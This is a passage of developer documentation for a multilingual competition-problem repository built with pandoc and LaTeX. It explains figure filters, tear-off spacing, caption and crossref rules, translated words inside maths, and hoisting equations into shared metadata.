Three steps, each in one place. `core/filters/pictures.lua` catches the attribute, **because pandoc
will not**: it reaches the AST and the LaTeX writer then drops every key it does not itself know.
The filter emits `\includegraphics`, not the final macro, so `convertor.py`'s existing
`post_regexes` still do the rewrite and the `.svg`-to-`.pdf` swap and the extension table stays in
one place. Then `tearoffheight` is an ordinary `Gin` key, defined as a no-op in
`core/latex/utilities.tex` -- defined rather than merely tolerated, since graphicx raises on an
option it has never heard of -- and `\tearoffPictures` redefines it to set the height. The tear-off
calls that inside the minipage which already groups each problem, so it rolls back on its own. That
is the same bargain as `\tightPictures`: the *including* context decides and the fragment stays the
same for everybody.

**Rebuilding the option list means owning everything pandoc's writer did with it**, which is where
the two rules in the filter come from. A dimension is **translated, not copied**: `height=50%` is
pandoc's notation for half the text height and its writer emits `0.5\textheight`, while a copied
`%` is TeX's comment character and swallows the rest of the option list, the closing bracket and
the file name with it -- a figure that fails on the next line with nothing pointing back at it.
And **every other attribute is passed through**, braced so that a value holding a comma stays one
option, and after ours so that an author restating `keepaspectratio` wins by position. pandoc's
own writer keeps `page`, `trim`, `clip` and `alt` and silently discards the rest of graphicx's
keys -- `angle`, `scale`, `origin`, `draft`, `viewport` -- and reproducing that whitelist here
would be a second copy of pandoc's taste going stale on pandoc's schedule. An unknown key now
reaches graphicx, which either honours it or stops the build naming it. The one shape left to
pandoc is a figure with **neither** dimension: that is already refused by name as a
`\pandocbounded`, so the filter hands it back untouched rather than inventing a second message
for the same mistake.

**`tp:`, the tear-off pregap, is the other half of the same problem -- the space *above* the
drawing.**
Measured on volume 29's Slovak tear-off, the gap between the last line of a statement and the top
of its figure is **7.3mm** out of the 94mm the problem has: 4.6mm of `\topsep` and `\partopsep`
from the `center` that `\insertPicture` opens, 2.1mm of `\parskip`, and 0.6mm of leading that
is not anybody's to take. Writing `tp: -5mm` takes five of them back, and the gap
measures 2.3mm instead -- the `\vspace` is honoured in full and nothing else on the page moves.

**Taking that 4.6mm from every drawing at once was tried and rejected**, and it is worth knowing
why so it is not tried twice. Zeroing `\topsep` and `\partopsep` inside `\tearoffPictures`
works and is cheap -- two `\setlength`, scoped by the minipage, leaving a 2.7mm gap -- but it
moved **178 tear-off pages**: every problem with a drawing in each of volume 29's nine languages,
and 43 more across chem `01`-`04`. The breathing room is right in most of them, so the default
stays and the knob is per figure. (It also moved two pages *downward*: a `problem-extra` sits
between two `\vfill` rather than at the top of its box, so a shorter block recentres instead of
rising and gives half its gain back above.)

**What the leftover space is for, instead, is centring the drawing in it.** `\tearoffPictures`
redefines `\insertPicture` so a figure floats in the white its problem leaves rather than hugging
the text with all of it underneath. The tear-off is the only document where that question even
has an answer -- a problem sits in a box of a fixed 94mm or 143mm, so there *is* a leftover; a
booklet column is free-flowing and has none. It moved **97 pages**, 5 to 9 per language in volume
29 and 36 across chem, by 0.3mm where the box is nearly full to 72mm where a short problem carries
a small drawing.

Three things decide it, and each was got wrong first:

- **`\stretch`, which is a second-order `fill`, not `\vfill`, which is a `fil`.** The minipage is
  `[t][94mm][t]` and that `t` puts a `\vss` at the foot of the box. Glue of the same order shares
  the slack, so against a `\vfill` the `\vss` would take a third of it and the drawing would land
  a third of the way down instead of halfway. (`\addvspace{\topsep}` from the `center` is *not* a
  problem, which is worth knowing because it looks like one: it treats a glue whose natural size
  is 0pt as no glue at all and appends rather than replacing.)
- **2 above, 1 below, and 1 more at the foot**, which `\tearoffTail` lays down after the problem's
  last line. Equal glue above and below is right only for a drawing that *ends* its problem; nine
  of volume 29's statements and a good many of chem's put a question after the figure, and with
  nothing to balance it that question was flung onto the bottom edge of the box, a whole leftover
  away from the drawing it belongs to. `chem/03`'s reaction scheme is the worked example. At 2:1:1
  a drawing that ends its problem is still at the middle of the white, and one that does not keeps
  its trailing line near it.
- **A `problem-extra` is centred as a block, so its own two `\vfill` had to become `\stretch` too**
  -- otherwise a figure inside one would outrank them and the block would stop being centred.
  It gets no `\tearoffTail`, because the glue below it is already there. Those pages are now
  centred exactly, where three competing `fil` used to put them a third of the way down.

The booklet and `problems.pdf` are untouched, every page but the colophon's timestamp.

It is **not** a `Gin` key and cannot be: an option list is read inside the `\makebox` that holds
the drawing, which is far too late to put glue above it. So the filter writes `\tearoffPregap{…}`
ahead of the include, and `core/latex/utilities.tex` defines that as a no-op which
`\tearoffPictures` turns into a `\vspace` -- one switch for both keys, group-local, rolled back
by the minipage. Honoured in the tear-off and nowhere else, which is the point: volume 29's
Slovak booklet and `problems.pdf` are page-for-page identical with the key set and without it,
every page but the colophon's timestamp. A negative skip tuned for a fixed-height box has no
business in a free-flowing column, and that is not hypothetical -- the eleven `answer.md` files
that carried hand-tuned negative `\vspace` went stale every time a drawing was resized, which is
why `\tightPictures` exists.

### Only a solution captions its figures

`figure_captions` in `modules/naboj/builder/renderer.py`, stated in both directions exactly as
`equation_numbering` is and for the same reason -- which of a module's files is a statement is the
module's own taxonomy. `core`'s is empty, and a file it does not mention keeps what it had.

**A statement does not**, because the number would point at something the contestant has not got.
**Nor does an answer**, and that is the same argument as `answer-literal`'s: an answer is a value,
not a step in a derivation, and a drawing there *is* the answer rather than an illustration of it.
Captioning one bought a number nothing references and, since 56 of the 57 answer figures passed no
caption, an `Obrázok N.M:` with nothing after the colon -- and because the counter is per problem,
a problem that drew in both its solution and its answer printed two different figures as
`Obrázok 23.1`. Turning it off unnumbers all 57, across 16 volumes, and the only printed words
lost in the whole corpus are `17/laser-target`'s one real answer caption.

**A caption is what makes pandoc emit a `figure`**, so it decides the number and the label
together. They are one decision, not two, and that is why the rule is worth stating:

- a label written onto an *uncaptioned* image reaches the page as nothing. 553 of the
  repository's hand-written labels did exactly that;
- so a figure captioned in one language and not another is numbered in one booklet and not
  another. `18/firework-bee/en` referenced its figure, nothing captioned it, and the English
  booklet printed **`??`** while `sk` and `cs` were fine.

Nothing is lost by dropping a statement's labels: of the 169 defined in statements, **not one is
referenced** from anywhere. All 46 figure crossrefs live in solutions and point at solutions.

**And the caption only happens if the image is alone in its block.** pandoc makes a `figure` out
of an image that is a paragraph to itself; one sitting on the line above or below some prose is
*inline*, and then the caption, the number and the label are all silently gone -- a bare
`\includegraphics` where a `\begin{figure}` was meant. A blank line is the whole of the fix, and
there is no error anywhere: the author wrote a caption, the renderer emitted it, pandoc read it as
the alt text of an inline image and the writer dropped it.

**A tag may span several lines**, because a long caption is wrapped with real newlines, so the
blank lines are wanted around the *whole* span. A detector that looks at the line after the
opening reports every wrapped caption as inline and is wrong about all of them -- `27/rio`,
`29/banked-turn`, `28/alphabet` and nine more were each a false positive of exactly that shape.

**198 picture tags in the corpus were not alone in their block**, and what that cost depended on
what the tag asked for. **42 of them, in 23 problems, passed a caption from inside a solution**
and lost it; all 42 are fixed, 5 because a crossref had to resolve to them -- `17/wall-bars`,
`17/coconut`, `17/rhombus-prism` and `17/laser-target`'s two, where volume `17` was printing
`viď obrázok ??` -- and the other 37 because the caption was written to be read. That one moves
the page by design: 37 new `figure` environments, 37 new labels, and every figure after each one
renumbers. The gate is therefore not byte-identity but that *nothing else* moved -- normalise the
`figure` wrapper away on both sides of the conversion and the TeX must be equal, which it was for
all 29 files.

**154 are left and not one of them loses anything that could print.** All of them are in a
statement or an answer, neither of which captions, so a blank line would change nothing: 93 in
statements and 56 in solutions that pass no caption -- those 56 would each gain an empty
`\caption{}` and a number nobody asked to reference -- and 5 in answers.

**A caption written where nothing captions is dead text, and 42 of them were deleted**: 41 in
statements, 35 inline and 6 correctly blocked, and the one real answer caption above. The gate
is the strict one, because the renderer was already dropping every one: all 3807 rendered
statements came back byte-identical, and of 4505 rendered answers 4448 did, the other 57
differing only by the empty-caption marker and the label leaving.

`18/firework-bee` was the first of these found and reads as the worked example: its English
booklet printed `??` for a figure that `sk` and `cs` numbered, and the cause was not the missing
caption the symptom suggested but the newline that was not there.

**An empty caption is written `![<!-- -->]`.** Not `![]` and not `![ ]` -- pandoc needs the alt
text to have content before it makes a `figure`, so both of those come out as a bare
`\includegraphics` with no number and no label, which is the state this rule exists to end. An
HTML comment is content to the parser and nothing on the page. Nobody types it; the tag emits it.

`convertor.py` used to delete `\caption{}` and its `\label` with it, under "Remove empty captions
and labels". That rule is gone. It put every such figure straight back to unnumbered, and it was
dead code until this made it live -- no source writes an empty alt and nothing under `build/`
carried a `\caption{}`.

### One key is one label

A `pictures:` key becomes `{#fig:<pid>:<key>}` and an `eq:` key `{#eq:<pid>:<key>}`, so a key
printed twice in one document defines its label twice: LaTeX says `multiply defined` and a
crossref lands on whichever copy was written last.

**For figures this is now structural rather than a thing to watch.** Only a solution captions,
so only a solution can define a figure label, and a key would have to be printed twice *in one
solution* to collide. 16 problems used to collide because their answer printed the drawing their
solution had shown; the fix was briefly a second `pictures:` entry per answer, and
`figure_captions` made all 16 of those entries unnecessary at once. They are gone again. Nothing
in the corpus duplicates a figure label today.

**For equations it is live, and `02/hilltop-gun` is the case.** Its solution solves the problem
twice, by two routes, and prints the same `eq.range` at the end of each to say the answers agree
-- two displays, two numbers, one label. The second call takes a `range_rotated:` entry whose
whole body is `(§ eq.range §)`, which splices the first rather than copying it: a bare `eq:`
reference is the raw LaTeX, so there is one equation, two labels, and no way for the two to
drift into disagreeing about the answer.

**A stale `.aux` reports this long after it is fixed.** The `\newlabel` entries LaTeX checks
against are the ones read from the *previous* run's `.aux`, so the first pass after the fix still
warns, and the log keeps that warning when no second pass is needed. Delete the `.aux` before
believing a `multiply defined` -- every one of these came back clean that way and only that way.

### A crossref is `[-@fig:…]`, because the sentence already has its noun

`[@fig:x]` prints the i18n prefix with the number -- `obrázok 1`, `figure 1`, `Abbildung 1` --
and `[-@fig:x]` prints the bare `1`. Write the prefix form **only where the prefix is the
sentence's only noun**: `wie in [@fig:x] gezeigt`, `(pozri [@fig:x])`. Everywhere else the
author has already written the noun, and the prefix form then prints it twice.

Nine sites did: `viď obrázok obrázok~1`, `na obrázku obrázok~2`, `z obrázka obrázok~1` --
`17/laser-target` three times, `17/wall-bars` and `13/daybreak` twice each, `17/coconut` and
`17/rhombus-prism` once. They are all the bare form now, against 96 that already were.

**In an inflected language the bare form is the only correct one**, which is the real argument
and not a matter of taste: the prefix is always nominative, so `na obrázku obrázok 2` is wrong
twice over, and only the author's own noun can take the case the sentence needs. Write the plain
space, not `\ ` -- 43 of the 46 Slovak sites do, and `spacing.lua` is not in this business.

**Nothing checks it.** The label resolves, the number is right, and the duplication is visible
only on the page -- which is how nine of them survived a sweep that counted every dangling
crossref in the corpus. `28/ice-ice-baby/hu` is the one left: `az alábbi ábrán: [@fig:…]` doubles
the noun *and* puts the number after it, where Hungarian writes `1. ábra`. That one needs the
sentence rewritten, so it is the author's.

### Converting one

`picture-literal` reports a hand-typed include naming a file the problem's own `pictures:` already
declares -- the figure counterpart of `value-equation-literal`, and silent where nothing is
declared, because a problem nobody has converted is not a problem with a defect in it.

The gate is sharper than byte-identity, because the caption rule is *supposed* to move the page:
**the file, the size and the caption's own text must not change**, and the only things that may
are the label and the empty-caption marker. Then count the dangling `[-@fig:…]` across the
scope's whole rendered output, which is the one thing a rename can break.

Four traps, each caught by that gate rather than by reading:

- **Offsets go stale across keys.** Replacing one figure's call sites shortens the file, so the
  next key's offsets are wrong -- `28/buzz-saw` lost the `Uv` of `Uvažujme`. Collect every
  replacement first and apply them per file in one descending pass.
- **`onô.svg` generates the key `on`**, which YAML 1.1 loads as the boolean `True`. The schema
  refuses it by name; avoid the whole `y/n/yes/no/on/off/true/false/null` set, and re-read each
  meta to check the keys came back as strings.
- **Two drawings may share one label.** `28/ice-ice-baby` labels both its statement figure and its
  solution figure `calippo`, which LaTeX never noticed because the statement one carried no
  `\label`. The key goes to whichever is captioned, or the crossref lands on the figure that has
  none.
- **A caption holding a Jinja tag cannot be a string argument**, since the tag ends at the first
  `§)`. That caption goes under `caption:` in the entry instead, per language or as a bare string
  where every language shares it:

  ```yaml
  pictures:
    toomuch:
      file: dimensions.svg
      height: 50mm
      caption:
        sk: 'Dĺžky pásikov; hrubo sú miesta, ktorými tečie viac ako $(§ Imax §)$.'
        en: 'Lengths of the strips; thick lines denote current higher than (§ Imax §).'
  ```

  Nothing lexes it there, so it needs no quoting: the text is emitted as written and the *next*
  render pass expands it, exactly as a tag inside a `blocks:` entry is. The call site stays the
  normal place for a caption and wins where both are given -- this is for the one case the call
  site cannot express. The four in `25/czechlights` and `25/public-transport` are the only ones
  in the repository that need it.

**Wrap a long caption across lines, with real newlines.** Jinja takes them inside a string literal,
and `Picture` emits the caption on one line, so where the break falls is free: a newline inside
`![…]` is a space to pandoc, and the `\caption{}` it writes sets identically either way. Encoding
the break as a `\n` escape instead gets it exactly backwards -- the break lands where it does
nothing and the long line where it hurts. That was done for one commit, and it put 21 call sites
over 120 characters, the longest at 249.

## A problem never says where another problem is

`$X$ follows from the previous problem` is a fact about **one document**, and a problem is not
the property of one document. It is picked out of a pool into a volume, and out of a volume into
a selection grouped by tag or chosen by hand -- and position is the one thing that does not
survive any of that. So: **no "the previous problem", no "problem 21", no "the first example of
this collection".**

**It is also the one reference nothing can check.** A crossref with no target is caught by
`reference-dangling`; "the previous problem" has no target to miss, which is why two of the
corpus's ten sites were printing something false and had shipped that way. `24/napkin2` is
problem 25 and calls `napkin1`, problem 14, *the previous problem*; `24/broken-cart` is problem
24 and opens *"Just like in previous problem `[-@sec:broken-cart:problem]`"*, where problem 23 is
a crane and the crossref points at `broken-cart`'s own statement. `19/onion-capacity` is the
furthest gone, sending its reader to *"the solution of problem 36 of the 2015 Náboj"* -- another
volume, by number, unresolvable by anyone holding the booklet.

Two ways to write it instead, and the second is the default:

- **`requires:` in the meta, plus a crossref to the required problem's own label.** A list of
  ids, beside `similar:` and meaning something stronger: `similar` is a suggestion that costs
  nothing if ignored, a `requires` is a dependency, so a document holding this problem and not
  that one prints `??`. An **id and never a path**, because the dependency crosses volumes --
  writing the volume in would be the same mistake one level up. Nothing reads it yet; its
  consumer is the selection build, which is what will refuse a selection whose `requires:` are
  not all in it.
- **Make the solution stand alone.** Where what is borrowed is a sentence or two -- which is most
  of these -- repeat them. It costs a line and the problem becomes reusable anywhere.

The ids already carry the relation in every case in the corpus: `deflected-speed` /
`deflected-ratio`, `napkin1` / `napkin2`, `thief` / `thief-pro`, `snow-thirst` / `snow-rate`. The
position was never the information.

`positional-reference` reports the shape, over eleven languages. Four things make it quiet, and
every one of them is live in the sources rather than invented for the test: an adjective off the
same stem (`problematic`, `problémový`, which is why the pattern is `problems?` and an explicit
list of `problém`'s endings rather than `problem\w*`); a modifier that in a head-final language
belongs to the word after it and not to the noun (Hungarian's *"solve the problem with the
**following** data"*, *"the **first** iteration of the problem"*), which is why the post-posed
order is accepted only for Spanish and Portuguese; *"in **this** example 1 and 2"*, where the
digits are shell numbers; and an **HTML comment**, where 37 files park the original above the
translation -- `23/thief-pro/ru` keeps the whole Slovak statement that way. That last one went
into `only_prose` rather than into the check, and **it moved nothing**: all 24 other checks over
all 33 naboj scopes report the same 2326 findings with it and without.

It matches over the whole text and not line by line, because a reference wraps -- `23/thief-pro`
writes `predošlej\núlohe`, and a line-based version missed that one and two Russian ones.

**Farsi is not covered and does not pretend to be.** Its forty problems would need the words
transcribed from a language nobody here reads, and a list that is wrong is worse than one that
says where it stops.

`23/worldbuilder` is reported four times and is narrative -- the exam *in the story* has a first
problem -- so it is the `audit: {ignore: ['positional-reference']}` case rather than a shape to
carve out: nothing in the sentence distinguishes it from a real one.

## Translated words inside maths

A word that appears inside maths has to change with the language, and writing it out per
language means a separate copy of the equation per language — which is how the copies
drift apart. Two tiers, because the vocabulary splits cleanly:

- **Recurring words** live in `core/i18n/<lang>.yaml` under `words:` and are reached as
  `(§ i18n.words['and'] §)`. `and` and `or` cannot be written `i18n.words.and` — they are
  Jinja keywords, hence the subscript form.
- **A word belonging to one problem** goes in `<problem>/<lang>/words.yaml`, flat `term: text`,
  beside that language's prose, and is reached as `(§ words.air §)`. Of the 190 words
  found inside `\text{}` across phys, 167 appear in exactly one problem, so this is the
  common case.

```yaml
# 21/pool-jump/sk/words.yaml          # 21/pool-jump/en/words.yaml
twin: 's'                             twin: 't'
```

**The directory is the language, so nothing inside the file repeats it.** `core/builder/words.py`
is the whole of the mechanism — the file name, the schema (`{ValidIdentifier: str}`), the loader
and the row view — and `LocalisedWords` needed no change to read it, because `core/i18n/<lang>.yaml`
was already one language per file.

**The lookup is keyed off the locale, never off the directory of the file being rendered**:
`<problem>/<locale>/words.yaml`, from the problem directory and the language being built. That is
not pedantry. `18/bathmobile/answer.md` sits at the *problem root*, because an answer in volumes
`14`–`18` is a value and needs no translated copy, and it is still rendered once per language; a
rule of "beside the file" finds nothing for it in any language.

**A locale with no file is not an error and still gets the box.** `words` is added to the context
unconditionally, so asking for a word a language has not got gives `\errorMessage{gap:cs}`, the
collected report and the nonzero exit — rather than a Jinja undefined, which is what a conditional
add would give and which says nothing about what is wrong.
`test/00/problems/error-presentations` renders `missing-word.md` under `cs`, a locale with no
directory at all, and exists to pin exactly that.

**It used to be a `words:` key in `meta.yaml`**, term → language → text. The key is no longer in
the schema, and the schema is strict, so a meta that still carries one fails validation naming it;
the audit's `words-in-meta` is what says where to move it.

Two placements were rejected and should not be re-proposed:

- **in the `.md` itself.** 84 translations under `source/` are symlinks, so
  `28/john-doe/pl/solution.md` *is* `en/solution.md`, and **eight live cases need a different word
  on either side of the link** — `vol` is `gulp` in English and `łyk` in Polish, `29/starlight`'s
  `emission` is `emisia` in Slovak and `emise` in Czech. One file cannot hold both. It also
  duplicates per file: five terms are needed by two or three files of their problem, and
  `21/pool-jump`'s `twin` is needed by `problem.md` and `solution.md`, which is the drift below.
- **a `<lang>/preamble.md`.** Fixes both and brings back a mechanism that was deleted, with no
  schema on it. If it is YAML it is not a `.md`, and then it is this.

**What the split costs is the one view where every language of a term sat together**, which is
where `21/pool-jump` was found. That is rebuilt rather than given up: `words.rows()` assembles
`term → language → text` back out of the files, and it is shown on the `/audit` page per volume
and in the editor beside the `words.yaml` being edited. `words.invert()` is the same turn for a
caller that has already read the files, which is what keeps `core/audit/sources.py` to one read.

A word is reached as `(§ i18n.andw §)` — the `w` because `and` is a Jinja keyword and
`i18n.and` will not parse. Only the keywords take it; `(§ i18n.therefore §)` is spelled as
written. `(§ i18n.words['and'] §)` still works and is the older spelling. `|q` and `|qq` wrap
a word in `\QText` / `\QQText`, so the whole thing is `(§ i18n.andw|qq §)`.

**There is no silent fallback, deliberately.** `default.yaml` holds no `words:`: `merge()`
would make whatever it held the fallback for every language, and a fallback for prose means a
Slovak booklet printing `therefore` — output that looks right until it is in print.

A word the language has not got is **boxed, not guessed**: the renderer emits
`\errorMessage{and:pl}`, which `core/latex/utilities.tex` sets as a red `\colorbox`, and
carries on to the end of the render. That is `\protectedInput`'s call for a missing file, for the
same reason — one absent word should not cost you the other 39 problems, and a translator wants
the whole booklet with the holes marked. **Then it fails**: the output is written, every gap is
reported at once, and the render exits nonzero, so the build goes red. There is no fallback to
English anywhere and never was — eight `core/i18n/*.yaml` said there was, which was a note
describing code that did not exist.

**The box is not the safety net.** Volume 19 printed `Missing file …onion…!` on page 42 in
every language for years while the build stayed green, and the output already carries some 1500
of these boxes, so one more does not stand out. The net is three things: every miss is collected,
reported once at the end of the render, and **the render then exits nonzero** — a warning is not a
failure, and that was the whole of the `onion` problem. `core/audit`'s `word-missing` check is the
fourth, and the only one that works without a build: it reads the sources, so it finds the gap in
every language at once before anyone renders anything. Fix the word; do not ship the box.

**A `symbol:` may itself carry a word's tag, at any depth.**
`symbol: '\rho_{(§ words.twin §)}'` resolves wherever the prose writes `(§ x.s §)`, and also
through an `eq:` entry that writes `(§ x.s §)` — which is three deep, since the entry arrives
in the first pass's output, `.s` resolves in the second and leaves the word's tag behind. That
used to reach the page as a literal `(§ words.twin §)`, because a render was exactly two passes.

**It is what a symbol wants whenever its index abbreviates a word**, and `27/antifreeze` is the
case that shows the cost of not doing it. Its ice was declared `m_\text{i}` and its antifreeze
`T_\text{a}`, the English letters, so `en`, `de` and `hu` could write `(§ m_ice.eq §)` and
`(§ Tz.s §)` while Slovak -- where the words are *ľad* and *zmes* -- had to spell
`$m_\text{ľ} = (§ m_ice §)$` and `$T_\text{z}$` out by hand. One language out of step is one
copy to drift, which is the whole argument. The three symbols carry `(§ words.ice §)` and
`(§ words.antifreeze §)` now, the Slovak file writes the same two tags the others do, and all
seven languages render byte-identically -- `cs` among them, which reads the Slovak file through
a symlink and needed its own `ľ` from `cs/words.yaml` to do so.

**`render_to_fixpoint` keeps passing until the output stops changing**, at least twice and at
most `MAX_RENDER_PASSES`, after which it raises rather than spinning. It costs nothing where
nothing nests: a pass over output with no tags left changes nothing, so an ordinary file still
renders exactly twice, and only the files that need a third pay for one.

`21/pool-jump` is the worked example and the reason to know this. Its index abbreviates a prose
word (Slovak's *Špagetka*, English's *twin*), so sk and cs wrote `\rho_s` while en and hu wrote
`\rho_t` — but the shared `eq:` entry all four rendered printed `\rho_s`, so **the English
booklet introduced the twin's density as ρ_t and then solved with ρ_s**, never saying they were
the same thing. One term in each language's `words.yaml` and each language is single again --
and it is the problem this whole arrangement is named after, which is why the row view exists:
the mismatch is one glance across a line and invisible across four files.

Resolution is lazy, so a language that never asks for a word does not need it —
`21/troll-science` writes the equation with translated subscripts in four of its six
languages and differently in the other two.

The point is that `eq:` then holds the equation once. `21/troll-science` is the worked
example: `v_{\text{dopad}}`, `v_{\text{impact}}` and `v_{\text{becsapódás}}` became one
equation with three `words:` entries.

Notation that does **not** need this, because it is language-neutral already: water is
`\ce{H2O}`, the Earth is `\Earth` (`core/latex/symbols.tex` defines it as `\oplus`), and a
word subscript is always `\text{}` — `E_{kin}` is wrong, `E_{\text{kin}}` is right.

> **`\text{}` against `\mathrm{}` is being reopened, and nothing has been changed yet.** The rule
> above, and `subscript-unwrapped`'s message in `core/audit/checks.py`, both say `\text{}`
> outright. The revision is that **`\mathrm{}` is the right wrapper for a *symbol*, and `\text{}`
> stays for a *word*** — which is a real distinction and not a mechanical one, since deciding
> which a given subscript is takes judgement per site. Deliberately deferred until the whole
> ancient archive has landed, so the pass is done once over the finished corpus rather than twice.
>
> The scale, so nobody starts it by accident: **1975 `\text{}` in phys** (762 of them subscripts,
> 4 superscripts) against 20 `\mathrm{}`; 1532 against 58 in seminar; 237 against 0 in chem; 537
> against 1 in scholar. Until it is settled, keep writing `\text{}` — a mixed corpus is worse than
> a consistent one that is about to change, and the check enforces `\text{}` today.

## Deduplicating across translations — and when not to

Hoisting an equation into `eq:` does two things, and only the first is about translations.
It removes the per-language latitude a translator otherwise has, deliberately: the physics is
the same in every language, and copies drift. And it takes the `{#eq:<pid>:<key>}` tail off the
author's hands, because **the key *is* the label** -- which is worth having wherever the
equation is written, and is why the next section applies to the monolingual trees too. But it is
not worth any cost. **A troll answer, an argument that only prose carries, an answer made of
words — these are worth leaving alone**, and the metas that do so say why in place.

Volume 28 is the worked set. All 22 of its drifted equations turned out to be localised
notation rather than disagreement, and the same three questions decided every one:

- **Does a subscript abbreviate a prose word, or is it declared?** `28/elevator` wrote `m_v`
  for an elevator in English, because Slovak's *výťah* had leaked everywhere — an undeclared
  abbreviation, so it follows the language, and is upright. `28/refills` says outright
  "denote the small bottle by the subscripts $s$" — a letter its own sentence defines is
  already right for its reader whatever it abbreviates, so those stay as declared, and stay
  italic, being indices rather than words.
- **Is it a term the statement defines?** Then it follows the reader's *statement*, not the
  prose it stands in. `28/john-doe` invents three units named per language, so Polish reads
  an English solution using `łyk` — the unit its own statement introduced. That is the
  opposite of the subscript rule above, and for a reason: the statement is what tells the
  reader what the word means.
- **Do the derivations actually agree?** `28/egging`'s Ukrainian reaches the answer another
  way and its `h` is the others' `H - h`. Bending one route onto the other to satisfy a
  check would be rewriting physics, so the four that agree share an `eq:` entry and Ukrainian
  keeps its own. Nothing is then duplicated, and the check goes quiet because there is
  genuinely nothing left to hoist.

The same applies to answers. `answer-literal` wants the result computed, and `28/central-lamp`
answers 100 % whatever its refractive index is, `28/gravity-sudoku` answers 0 because a
solved sudoku's rows all sum to 45, and `28/balance-me` answers which two of nine planets
are left over. None is the output of a calculation; all three carry
`audit: {ignore: ['answer-literal']}` with the reason, and `value_status` honours that.

### Inline maths drifts too

Everything above is about display blocks, and inline spans have the same problem — worse, if
anything, because a span buried in a sentence is where nobody looks. **An inline span worth
hoisting is one that states a relation.** Concretely, `hoistable-inline` reports a span that,
after `strip_maths_whitespace`, is written out in two or more of a problem's real files and

- **carries a relation symbol** — `=`, `\doteq`, `\approx`, `\equiv`, `\propto`, or an
  inequality `<`, `>`, `\leq`, `\geq`, `\neq`, `\simeq`, `\cong`, `\sim`, `\ll`, `\gg`. An
  inequality is as much a statement as an equality: `$T_1 < T_H < T_2$` is a claim about the
  problem, `$\frac{r}{2}$` is a noun. Arrows are deliberately *not* in the set — `\to` is a limit
  (`\lim_{x \to 0}`) as often as it is a statement, and no regex tells the two apart;
- **and is at least 15 characters.** `$a = b$` reads better where it stands. The median span in
  the repository is 7 characters and 38 % are one to three, so the threshold is what separates a
  statement from a symbol, not a long span from a short one. `inline-long` at 90 is a different
  question — source readability of one span — and the two barely overlap.

Three things are excluded because each has its own home, and hoisting them would put the value in
the wrong one:

| excluded | belongs in | spelled |
|---|---|---|
| a bare `\qty{3.0}{\metre}` | `values:` | `(§ x §)`, `(§ x\|f2 §)` |
| `\alpha = \ang{45}` | `values:` | `(§ x.eq §)`, which picks `=` or `\approx` by `prints_exactly` |
| `F_{\text{miska}} = Mg` | `words:` | `(§ words.bowl §)` |

**`=` inside `[…]` is not a relation.** siunitx options are key–value — `\qty[per-mode = symbol]{…}`,
`\qty[parse-numbers = false]{…}` — and counting those would have added 22 false positives across
phys. The presence of such an option still means the span is doing something unusual and is worth
a glance; it is just not a statement.

**Spacing is the other half of the case.** `$a = b$` and `$a=b$` typeset identically, so nothing
ever forced the two to agree, and across phys 40 of 355 candidates are already written both ways —
`20/race` has `\frac{v_1}{v_2} = \frac{100}{80} = \frac{5}{4}` and the unspaced form of the same
line. One `eq:` entry settles the spelling once, which is a reason to hoist over and above keeping
the languages in step, and the check says so when it finds more than one spelling.

The hoist itself is mechanical: the fragment moves into `eq:` under a key, every copy becomes
`(§ eq.<key>|inl §)`, and **every language goes together**. Hoisting `sk` alone would leave `en`
holding a literal copy of something that now also lives in the meta — three spellings instead of
two, one of them indirect, which is worse than leaving it.

Volume 29 is the worked set: 53 fragments across 19 problems, `sk` and `en` together, and every
one of its files renders byte-identically before and after. That is the proof a
hoist wants — `|inl` emits exactly `$…$` around the fragment, so anything that moves the output is
a mistake. The one left alone is `29/order-mass`, whose `3 \cdot 16 = 48` is arithmetic done in a
sentence rather than a named relation; it carries `audit: {ignore: ['hoistable-inline']}` saying
so, the same way the `answer-literal` exemptions do.

The check is silent outside the multilingual trees. `chem`, `seminar/FKS`, `scholar/TA1` and
`fks-naboj` have one language and nothing to drift apart from.

### A labelled display belongs in `eq:`, whatever the language count

The rule above is about drift, and so it has nothing to say about a tree with one language. That
left `hoistable-equation` -- which reports only an equation written out in *two* files -- silent
across `02`-`17`, all of them `sk` alone, and across the whole of chem. It was the wrong test,
and the cost of trusting it was 494 blocks in `10` and `12`-`17` that no sweep had ever seen.

**The key is the label.** `(§ eq.range|disp('.') §)` prints `{#eq:hilltop-gun:range}` by itself,
so hoisting is one fewer thing to type and one fewer place to misspell a problem id, and that is
true of a monolingual solution as much as a translated one. One copy in a meta is still one place
to find the equation.

**884 equations went into `eq:` on 2026-10-07**, which finished naboj: 783 labelled displays --
522 in phys `10`, `12`-`18` and `pool`, 261 in chem -- the 47 `$${ … }$$` below, 10 whose labels
had to be renamed before they could become keys, 32 in `pool` that carried no label at all, and
12 inline fragments. What is left is three per-language variants and the four unlabelled
shorthand blocks named below.

**What is not hoisted, and why**, since both halves follow from the same rule:

- **A display in a statement.** It carries no label -- see *A problem statement never numbers its
  equations* -- so there is no key, and giving it one would print a number in the margin of a
  problem the contestant is reading under time pressure. 40 of those.
- **A display in an answer file.** An answer is a value, not a step in a derivation. 13 of those.
- **A language whose derivation genuinely differs**, whose block then wants a key the shared
  entry already holds: `28/egging`'s Ukrainian, whose `h` is the others' `H - h`, and
  `27/takeoff`'s German. Three blocks, and bending either onto the shared entry would be
  rewriting the physics.

**The gate is byte-identical rendered Markdown**, which is stricter than the TeX gate the
shorthand needed: `disp` prefixes every line of its content with four spaces and re-attaches the
label the key implies, so a block already written that way round-trips exactly. 267 of 270 chem
files came back unchanged, and every phys file did. Three traps, each caught by that comparison
and not by reading:

- **A body written at zero or two spaces** is re-indented to four. Inert to TeX, so assert on the
  converted TeX with leading whitespace normalised and it disappears.
- **A space before the terminal punctuation** -- `\lambda ,` -- closes up when the filter
  re-attaches the stop. Also inert; maths mode ignores it.
- **A `.` that belongs to a control sequence.** `pool/radioactive-bath` ends a row with `\ \.`,
  and a rule that strips a trailing stop leaves a bare `\ \` behind. Take the stop only when no
  backslash precedes it.

**A label that is not a valid key has to be renamed first.** `ValidIdentifier` is ASCII
`^[A-Za-z_][A-Za-z_0-9]*$`, so `factor-out`, `moles-tnt`, `2hg` and `x+` could not become keys;
12 were renamed, and it is safe exactly because none was referenced and a display's printed
number is positional rather than taken from its name. Two were malformed rather than merely
hyphenated, and both were invisible until something looked: `chem/03/spektrofoto` carried
`{#eq:spektrofot:dissoc}` -- a typo in the problem id, which is why `hoistable-equation` had been
skipping that block -- and `chem/03/banský-skanzen`'s label had no `<pid>:<key>` split at all.

**Labelling an unlabelled solution display is a separate decision and moves the page.** It is the
right one -- `equation_numbering` says a solution's displays are numbered, and
`solution-unlabelled` asks for it -- but byte-identity is then the wrong gate, because a number
